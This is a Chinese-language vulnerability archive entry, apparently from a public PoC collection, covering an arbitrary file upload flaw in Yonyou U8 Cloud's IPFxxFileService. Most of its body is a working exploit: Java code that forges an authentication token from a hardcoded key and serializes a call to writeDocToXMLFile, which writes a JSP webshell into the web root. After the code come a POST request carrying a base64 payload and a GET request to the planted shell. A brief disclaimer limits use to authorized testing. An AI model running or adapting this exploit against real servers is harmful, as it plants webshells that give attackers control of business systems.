---
title: 用友 U8 Cloud IPFxxFileService 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 用友
product: 用友U8 Cloud
published: '2025-09-18 14:08:11'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/61882ac0-de37-434b-9859-d1ba70eec37a
biupoc_url: https://poc.biu.life/ti/TwBy2rO6PUsuSOMH3I3ToY-gJ_diRh0q9Gp73bHyU77wvjEajOxGXDSKkL4kYxhUjxHNKb4N-xPQD0AwOQzf9dgt-045WE9WY8VRtfGwlQ13grD3
references:
- https://www.cnblogs.com/Domren/articles/19242469
- https://github.com/adeljck/YongYou-Exploit
- https://cn-sec.com/archives/4921912.html
- https://cn-sec.com/archives/4700753.html
- https://dev.to/sharon_42e16b8da44dabde6d/critical-file-upload-vulnerability-in-yonyou-u8-cloud-ipfxxfileservice-22k1
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-U8-cloud-upload.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2139512.html
- https://blog.csdn.net/qq_34780861/article/details/137263288
---

# 用友 U8 Cloud IPFxxFileService 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TwBy2rO6PUsuSOMH3I3ToY-gJ_diRh0q9Gp73bHyU77wvjEajOxGXDSKkL4kYxhUjxHNKb4N-xPQD0AwOQzf9dgt-045WE9WY8VRtfGwlQ13grD3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：用友U8 Cloud
- **收录日期**：2025-09-18 14:08:11
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
import nc.bs.framework.common.InvocationInfo;
import nc.bs.framework.comn.NetObjectOutputStream;
import nc.bs.framework.exception.FrameworkRuntimeException;
import nc.bs.framework.server.token.MD5Util;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.security.MessageDigest;
import java.util.Base64;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;


public class ServiceDispatcherServlet {
    public static void main(String[] args) throws Exception {
        byte[] data = createData("./shell.jsp");

        String userCode = "1";
        String service = "nc.itf.uap.pfxx.IPFxxFileService";

        String method = "writeDocToXMLFile";
        Class[] classes = {byte[].class, String.class};
        Object[] params = {data, "webapps/u8c_web/34d1866c365ac0092638a075e2c13aac.jsp"};
        InvocationInfo invocationInfo = new InvocationInfo(service, method, classes, params);
        invocationInfo.setUserCode(userCode);
        invocationInfo.setToken(genToken(userCode));
        FileOutputStream fos = new FileOutputStream("./ser1.bin");
        NetObjectOutputStream.writeObject(fos, invocationInfo);

        byte[] bytes = Files.readAllBytes(Paths.get("./ser1.bin"));
        String s = Base64.getEncoder().encodeToString(bytes);
        System.out.println(s);
    }

    public static byte[] createData(String filePath) throws IOException {
        return Files.readAllBytes(Paths.get(filePath));
    }

    private static byte[] md5(byte[] key, byte[] tokens) {
        MessageDigest md = null;

        try {
            md = MessageDigest.getInstance("SHA-1");
            md.update(tokens);
            md.update(key);
            return md.digest();
        } catch (Exception var5) {
            Exception e = var5;
            throw new FrameworkRuntimeException("md5 error", e);
        }
    }

    public static String genToken(String userCode) {
        byte[] md5 = md5("ab7d823e-03ef-39c1-9947-060a0a08b931".getBytes(), userCode.getBytes());
        return MD5Util.byteToHexString(md5);
    }
}


POST /ServiceDispatcherServlet HTTP/1.1

{{base64decode(AAACPHJxiQF7uQPbFPuWMWS63hJKY0Wrr6QW0Rp3mKSWQODMh32wwokYgFxrSBJebabPcsPNLdxM0ggqZIJL/G2pXxfHvj/ahsaZ0fOq4z/MKsxrrNPo+jtCHyluJxo8WsNEVTOMSptUvg9vV+mBmbxBGqjDyTCeFv/QsLZKC2Hjcpw16TuhhjxIfHzzIJK6bFsntA5AfYiPfR6FbCx5rAjAFzy08z5Dt+O0c2XFVXmsM+ftJCiqqc0JURGGBXaNReUrio3N85Eq8O/BWsAlSBF9n5dqCWYmdvvNVSgQDnitNqzcKUJZ9kGaq38y6V2iyWSxYhqS9ptLC4pgwJ4TMIE2C7ww1Xh/CfvOMJGkfQSt2wxtb0dqSAWhi97MxuuYQZqrfzLpXaJp+vmlLVDPDhWuErgjOqmafs7r5UbzIAiw89xIc9r1rjtDqRfg8Jl/hDngEwYt/veRmZ8dRAD4A/zNtTbRFdZTUxr6j+4+s3gC9p+YtILUhQxYuN/ig1LrmlydZh2WkjGBDrDhT+ARRFpyQr5ojkM/4jaoTwppjWa3xSLrMUs5mW6N9Nk8CBe1AUVkGet0lixQ2TUlK5AeCi1TswwuLKdwQAvmva/YKp2r3S7439N6YHq0dIhMFQR+4m1nJrDjDSlO2Oo4VDI8bBT5LqgoGK+KGz5DgFtRuljnaYhZZTg1kcLJjpTCWYTcxCdkLnaPbNTC8eyXmoSN1N057khQIprPbtbM/j7fmjfQ+LAjzlE/x/RUQJbHkuLQ)}}

GET /34d1866c365ac0092638a075e2c13aac.jsp HTTP/1.1
```

独立文件：[`pocs/2025/2025_用友-u8-cloud-ipfxxfileservice-任意文件上传漏洞.http`](../../pocs/2025/2025_用友-u8-cloud-ipfxxfileservice-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/61882ac0-de37-434b-9859-d1ba70eec37a
- https://www.cnblogs.com/Domren/articles/19242469
- https://github.com/adeljck/YongYou-Exploit
- https://cn-sec.com/archives/4921912.html
- https://cn-sec.com/archives/4700753.html
- https://dev.to/sharon_42e16b8da44dabde6d/critical-file-upload-vulnerability-in-yonyou-u8-cloud-ipfxxfileservice-22k1
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-U8-cloud-upload.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2139512.html
- https://blog.csdn.net/qq_34780861/article/details/137263288
